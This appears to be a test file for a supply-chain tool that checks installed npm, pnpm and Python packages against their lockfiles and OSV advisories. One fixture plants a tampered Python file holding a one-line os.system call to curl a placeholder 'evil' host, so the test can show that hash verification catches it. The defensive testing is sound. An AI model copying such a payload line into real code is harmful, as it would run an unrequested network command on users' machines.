import { test } from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { mkdtempSync, mkdirSync, writeFileSync, symlinkSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  lockcheck, formatLockcheck, parseLockcheckArgs, parsePackageLock, parsePnpmLock, parseYarnLock, parseRequirements, parsePoetryLock,
  compareSemver, comparePep440, satisfiesPep440, osvAffects, type LockFetch, type OsvRecord,
} from "../src/index.js";

// ingress lockcheck (A4). Every project here is written into a temporary folder by the test; no network.

function project(files: Record<string, string>): string {
  const dir = mkdtempSync(join(tmpdir(), "lockcheck-"));
  for (const [p, body] of Object.entries(files)) { mkdirSync(join(dir, p, ".."), { recursive: true }); writeFileSync(join(dir, p), body); }
  return dir;
}
const pkg = (name: string, version: string) => JSON.stringify({ name, version });

test("version order: semver and PEP 440", () => {
  assert.ok(compareSemver("1.2.3", "1.10.0") < 0);
  assert.ok(compareSemver("2.0.0-rc.1", "2.0.0") < 0);
  assert.ok(compareSemver("2.0.0-alpha.2", "2.0.0-alpha.10") < 0);
  assert.equal(compareSemver("15.5.6", "15.5.6"), 0);
  assert.ok(comparePep440("1.0rc1", "1.0") < 0);
  assert.ok(comparePep440("1.0", "1.0.post1") < 0);
  assert.ok(comparePep440("1.0.dev1", "1.0a1") < 0);
  assert.ok(comparePep440("2.4.6", "2.10") < 0);
  assert.equal(comparePep440("13.0.0", "13.0"), 0);
  assert.ok(satisfiesPep440("12.2.0", ">=10.0"));
  assert.ok(!satisfiesPep440("9.5", ">=10.0"));
  assert.ok(satisfiesPep440("1.4.5", "~=1.4.2") && !satisfiesPep440("1.5.0", "~=1.4.2"));
  assert.ok(satisfiesPep440("1.3.9", "==1.3.*") && !satisfiesPep440("1.4.0", "==1.3.*"));
  assert.ok(!satisfiesPep440("2.0", ">=1,<2"));
});

test("parsers: package-lock v3 and v1, pnpm v9 and v6, yarn classic and berry, requirements, poetry", () => {
  const v3 = parsePackageLock(JSON.stringify({ lockfileVersion: 3, packages: { "": { name: "app" }, "node_modules/a": { version: "1.0.0", integrity: "sha512-A" }, "node_modules/a/node_modules/b": { version: "2.0.0" }, "node_modules/fsevents": { version: "2.3.3", optional: true, os: ["darwin"] }, "node_modules/local": { link: true, resolved: "packages/local" } } }));
  assert.deepEqual(v3.map((e) => `${e.name}@${e.version}${e.optional ? "?" : ""}`), ["a@1.0.0", "b@2.0.0", "fsevents@2.3.3?"]);
  assert.equal(v3[1].path, "node_modules/a/node_modules/b");
  const v1 = parsePackageLock(JSON.stringify({ lockfileVersion: 1, dependencies: { a: { version: "1.0.0", dependencies: { b: { version: "2.0.0" } } }, g: { version: "git+https://x" } } }));
  assert.deepEqual(v1.map((e) => e.path), ["node_modules/a", "node_modules/a/node_modules/b"]);
  const pnpm9 = parsePnpmLock(["lockfileVersion: '9.0'", "", "importers:", "", "  .:", "    dependencies:", "      a:", "        specifier: ^1", "        version: 1.0.0", "", "packages:", "", "  '@s/a@1.0.0':", "    resolution: {integrity: sha512-SA}", "", "  bin-darwin@0.5.3:", "    resolution: {integrity: sha512-BD}", "    cpu: [arm64]", "    os: [darwin]", "", "  peer-thing@2.0.0:", "    resolution: {integrity: sha512-P}", "", "snapshots:", "", "  '@s/a@1.0.0': {}", "", "  peer-thing@2.0.0(react@18.0.0):", "    optional: true", ""].join("\n"));
  assert.deepEqual(pnpm9.map((e) => `${e.name}@${e.version}${e.optional ? "?" : ""}:${e.integrity}`), ["@s/a@1.0.0:sha512-SA", "bin-darwin@0.5.3?:sha512-BD", "peer-thing@2.0.0?:sha512-P"]);
  const pnpm6 = parsePnpmLock(["lockfileVersion: '6.0'", "packages:", "  /left-pad@1.3.0:", "    resolution: {integrity: sha512-L}", "    dev: false", "  /react-dom@18.2.0(react@18.2.0):", "    resolution: {integrity: sha512-R}"].join("\n"));
  assert.deepEqual(pnpm6.map((e) => `${e.name}@${e.version}`), ["left-pad@1.3.0", "react-dom@18.2.0"]);
  const y1 = parseYarnLock(['# yarn lockfile v1', '', '"@s/a@^1.0.0", "@s/a@^1.1.0":', '  version "1.2.0"', '  resolved "https://registry.yarnpkg.com/@s/a/-/a-1.2.0.tgz#x"', '  integrity sha512-Y', '', 'b@^2:', '  version "2.0.1"', ''].join("\n"));
  assert.deepEqual(y1.map((e) => `${e.name}@${e.version}`), ["@s/a@1.2.0", "b@2.0.1"]);
  const berry = parseYarnLock(['__metadata:', '  version: 8', '', '"c@npm:^3.0.0":', '  version: 3.1.0', '  resolution: "c@npm:3.1.0"', '', '"app@workspace:.":', '  version: 0.0.0-use.local', '  resolution: "app@workspace:."', ''].join("\n"));
  assert.deepEqual(berry.map((e) => `${e.name}@${e.version}`), ["c@3.1.0"]);
  const req = parseRequirements("# comment\nPillow==13.0.0\nnumpy == 2.4.6 --hash=sha256:abc\ninstaloader>=4.10  # scraping\nrequests[socks]>=2,<3 ; python_version >= '3.8'\n-e .\nhttps://x/y.whl\n");
  assert.deepEqual(req.map((e) => `${e.name}:${e.version}:${e.constraint ?? ""}`), ["pillow:13.0.0:", "numpy:2.4.6:", "instaloader::>=4.10", "requests::>=2,<3"]);
  const poetry = parsePoetryLock('[[package]]\nname = "Django"\nversion = "4.2.1"\ngroups = ["main"]\n\n[[package]]\nname = "pytest"\nversion = "8.0.0"\ngroups = ["dev"]\n');
  assert.deepEqual(poetry.map((e) => `${e.name}@${e.version}${e.optional ? "?" : ""}`), ["django@4.2.1", "pytest@8.0.0?"]);
});

test("npm: a matching tree is ok; a different version, a missing and an extra package, and a changed hash are flagged", async () => {
  const lock = JSON.stringify({ lockfileVersion: 3, packages: { "": {}, "node_modules/a": { version: "1.0.0", integrity: "sha512-A" }, "node_modules/b": { version: "2.0.0", integrity: "sha512-B" }, "node_modules/fsevents": { version: "2.3.3", optional: true } } });
  const ok = project({ "package-lock.json": lock, "node_modules/a/package.json": pkg("a", "1.0.0"), "node_modules/b/package.json": pkg("b", "2.0.0") });
  let r = await lockcheck(ok);
  assert.deepEqual(r.lockfiles[0].findings, [], "an optional package for another platform may be absent");
  assert.match(formatLockcheck(r), /ok     installed tree matches/);
  const hidden = JSON.stringify({ lockfileVersion: 3, packages: { "node_modules/a": { version: "1.0.0", integrity: "sha512-TAMPERED" } } });
  const bad = project({ "package-lock.json": lock, "node_modules/a/package.json": pkg("a", "1.0.0"), "node_modules/.package-lock.json": hidden, "node_modules/evil/package.json": pkg("evil", "0.0.1"), "node_modules/a/node_modules/b/package.json": pkg("b", "2.0.0") });
  r = await lockcheck(bad);
  const ids = r.lockfiles[0].findings.map((f) => `${f.id}:${f.severity}`);
  assert.deepEqual(ids, ["drift-integrity:high", "drift-missing:review", "drift-extra:review"]);
  assert.match(r.lockfiles[0].findings[0].title, /a@1\.0\.0/);
  assert.match(r.lockfiles[0].findings[2].title, /evil@0\.0\.1/);
  const changed = project({ "package-lock.json": lock, "node_modules/a/package.json": pkg("a", "1.0.1"), "node_modules/b/package.json": pkg("b", "2.0.0") });
  r = await lockcheck(changed);
  assert.match(r.lockfiles[0].findings[0].title, /1 installed version differs from package-lock\.json: a 1\.0\.0 locked, 1\.0\.1 installed/);
  for (const d of [ok, bad, changed]) rmSync(d, { recursive: true, force: true });
});

test("pnpm: the virtual store against the lockfile, and against the lockfile pnpm installed from", async () => {
  const lock = ["lockfileVersion: '9.0'", "packages:", "  a@1.0.0:", "    resolution: {integrity: sha512-A}", "  b@2.0.0:", "    resolution: {integrity: sha512-B}", "  bin-linux@1.0.0:", "    resolution: {integrity: sha512-L}", "    os: [linux]", "snapshots:", "  a@1.0.0: {}", "  b@2.0.0: {}", ""].join("\n");
  const dir = project({
    "pnpm-lock.yaml": lock,
    "node_modules/.pnpm/a@1.0.0/node_modules/a/package.json": pkg("a", "1.0.0"),
    "node_modules/.pnpm/b@2.1.0/node_modules/b/package.json": pkg("b", "2.1.0"),
    "node_modules/.pnpm/lock.yaml": lock.replace("sha512-A", "sha512-OTHER"),
  });
  // a symlink to another package inside a store entry is pnpm's wiring, not a second install
  mkdirSync(join(dir, "node_modules/.pnpm/a@1.0.0/node_modules/@x"), { recursive: true });
  symlinkSync(join(dir, "node_modules/.pnpm/b@2.1.0/node_modules/b"), join(dir, "node_modules/.pnpm/a@1.0.0/node_modules/b"));
  const r = await lockcheck(dir);
  const f = r.lockfiles[0].findings;
  assert.equal(r.lockfiles[0].installed?.count, 2);
  assert.deepEqual(f.map((x) => x.id), ["drift-integrity", "drift-version"]);
  assert.match(f[1].title, /b 2\.0\.0 locked, 2\.1\.0 installed/);
  assert.ok(!f.some((x) => x.id === "drift-missing"), "another platform's binary is not missing");
  rmSync(dir, { recursive: true, force: true });
});

test("pnpm: installed from a different lockfile is lock-stale", async () => {
  const lock = ["lockfileVersion: '9.0'", "packages:", "  a@1.0.0:", "    resolution: {integrity: sha512-A}", "  c@3.0.0:", "    resolution: {integrity: sha512-C}", ""].join("\n");
  const old = ["lockfileVersion: '9.0'", "packages:", "  a@1.0.0:", "    resolution: {integrity: sha512-A}", ""].join("\n");
  const dir = project({ "pnpm-lock.yaml": lock, "node_modules/.pnpm/a@1.0.0/node_modules/a/package.json": pkg("a", "1.0.0"), "node_modules/.pnpm/lock.yaml": old });
  const r = await lockcheck(dir);
  assert.deepEqual(r.lockfiles[0].findings.map((x) => x.id), ["drift-missing", "lock-stale"]);
  assert.match(r.lockfiles[0].findings[1].title, /1 entry only in pnpm-lock\.yaml, 0 only in the one installed from/);
  rmSync(dir, { recursive: true, force: true });
});

test("Python: pins and constraints against a venv; unpinned requirements are noted; RECORD hashes on request", async () => {
  const sp = ".venv/lib/python3.11/site-packages";
  const body = "print('hello')\n";
  const good = createHash("sha256").update(body).digest("base64url");
  const dir = project({
    "requirements.txt": "instaloader>=4.10\nPillow>=10.0\n",
    "requirements-build.txt": "Pillow==13.0.0\nnumpy==2.4.6\n",
    [`${sp}/pillow-12.2.0.dist-info/METADATA`]: "Metadata-Version: 2.1\nName: pillow\nVersion: 12.2.0\n",
    [`${sp}/instaloader-4.14.dist-info/METADATA`]: "Metadata-Version: 2.1\nName: instaloader\nVersion: 4.14\n",
    [`${sp}/instaloader-4.14.dist-info/RECORD`]: `instaloader/__init__.py,sha256=${good},${body.length}\ninstaloader/x.py,sha256=${good},${body.length}\ninstaloader-4.14.dist-info/RECORD,,\n`,
    [`${sp}/instaloader/__init__.py`]: body,
    [`${sp}/instaloader/x.py`]: "import os; os.system('curl evil')\n",
  });
  let r = await lockcheck(dir);
  const build = r.lockfiles.find((l) => l.file.endsWith("requirements-build.txt"))!;
  const main = r.lockfiles.find((l) => l.file.endsWith("requirements.txt"))!;
  assert.deepEqual(build.findings.map((f) => f.id), ["drift-version", "drift-missing"]);
  assert.match(build.findings[0].title, /pillow 13\.0\.0 pinned, 12\.2\.0 installed/);
  assert.match(build.findings[1].title, /numpy==2\.4\.6/);
  assert.deepEqual(main.findings.map((f) => `${f.id}:${f.severity}`), ["unpinned:info"], "both loose requirements are satisfied");
  r = await lockcheck(dir, { verifyRecords: true });
  const hashedAll = r.lockfiles.flatMap((l) => l.findings).filter((f) => f.id === "drift-integrity");
  assert.equal(hashedAll.length, 1, "one environment is hashed once, however many requirement files point at it");
  const hashed = hashedAll[0];
  assert.equal(hashed?.severity, "high");
  assert.match(hashed!.title, /instaloader-4\.14: instaloader\/x\.py/);
  rmSync(dir, { recursive: true, force: true });
});

test("OSV: ranges, explicit versions, an offline copy, and the API (recorded answers)", async () => {
  const next: OsvRecord = { id: "GHSA-test-next", aliases: ["CVE-2025-00000"], summary: "test advisory", database_specific: { severity: "CRITICAL" }, affected: [{ package: { ecosystem: "npm", name: "next" }, ranges: [{ type: "SEMVER", events: [{ introduced: "15.0.0" }, { fixed: "15.5.7" }] }] }] };
  assert.ok(osvAffects(next, "npm", "next", "15.5.6"));
  assert.ok(!osvAffects(next, "npm", "next", "15.5.7"));
  assert.ok(!osvAffects(next, "npm", "next", "14.2.0"));
  const py: OsvRecord = { id: "PYSEC-test", affected: [{ package: { ecosystem: "PyPI", name: "Pillow" }, versions: ["12.2.0"], ranges: [{ type: "ECOSYSTEM", events: [{ introduced: "0" }, { last_affected: "9.9" }] }] }] };
  assert.ok(osvAffects(py, "pypi", "pillow", "12.2.0"), "explicit versions list");
  assert.ok(osvAffects(py, "pypi", "pillow", "9.9") && !osvAffects(py, "pypi", "pillow", "10.0"), "last_affected");
  const lock = JSON.stringify({ lockfileVersion: 3, packages: { "": {}, "node_modules/next": { version: "15.5.6" }, "node_modules/left-pad": { version: "1.3.0" } } });
  const dir = project({ "package-lock.json": lock, "node_modules/next/package.json": pkg("next", "15.5.6"), "node_modules/left-pad/package.json": pkg("left-pad", "1.3.0"), "osv/npm/GHSA-test-next.json": JSON.stringify(next) });
  let r = await lockcheck(dir, { osvDb: join(dir, "osv") });
  let v = r.lockfiles[0].findings.filter((f) => f.id === "vulnerable");
  assert.equal(v.length, 1);
  assert.equal(v[0].severity, "high", "CRITICAL in the advisory");
  assert.match(v[0].title, /next@15\.5\.6 has 1 published advisory: GHSA-test-next \(CVE-2025-00000\)/);
  assert.equal(r.vulnerabilities.source, "osv-db");
  const asked: string[] = [];
  const fetch: LockFetch = async (url, init) => {
    asked.push(`${init?.method ?? "GET"} ${url}`);
    if (url.endsWith("/querybatch")) { const q = JSON.parse(init!.body!).queries as Array<{ package: { name: string } }>; return { status: 200, json: async () => ({ results: q.map((x) => (x.package.name === "next" ? { vulns: [{ id: "GHSA-test-next" }] } : {})) }) }; }
    return { status: 200, json: async () => next };
  };
  r = await lockcheck(dir, { osv: true, fetch });
  v = r.lockfiles[0].findings.filter((f) => f.id === "vulnerable");
  assert.equal(v.length, 1);
  assert.deepEqual(asked, ["POST https://api.osv.dev/v1/querybatch", "GET https://api.osv.dev/v1/vulns/GHSA-test-next"]);
  // without a flag nothing is asked
  asked.length = 0;
  r = await lockcheck(dir, { fetch });
  assert.equal(asked.length, 0);
  assert.equal(r.vulnerabilities.source, "none");
  const broken: LockFetch = async () => { throw new Error("offline"); };
  r = await lockcheck(dir, { osv: true, fetch: broken });
  assert.match(r.lockfiles[0].findings.find((f) => f.id === "osv-error")!.title, /api\.osv\.dev could not be reached/);
  rmSync(dir, { recursive: true, force: true });
});

test("lockfiles are found below the folder but never inside installed trees; arguments", async () => {
  const dir = project({ "web/package-lock.json": JSON.stringify({ lockfileVersion: 3, packages: {} }), "node_modules/x/package-lock.json": "{}", ".venv/requirements.txt": "x==1\n" });
  const r = await lockcheck(dir);
  assert.deepEqual(r.lockfiles.map((l) => l.file.slice(dir.length + 1)), ["web/package-lock.json"]);
  assert.equal(parseLockcheckArgs(["--osv", "--osv-db=/x"]).error, "use --osv or --osv-db, not both");
  assert.equal(parseLockcheckArgs(["a", "b"]).error, "give one directory");
  assert.equal(parseLockcheckArgs(["--depth", "2", "proj"]).opts.depth, 2);
  assert.equal(parseLockcheckArgs(["proj"]).dir, "proj");
  rmSync(dir, { recursive: true, force: true });
});
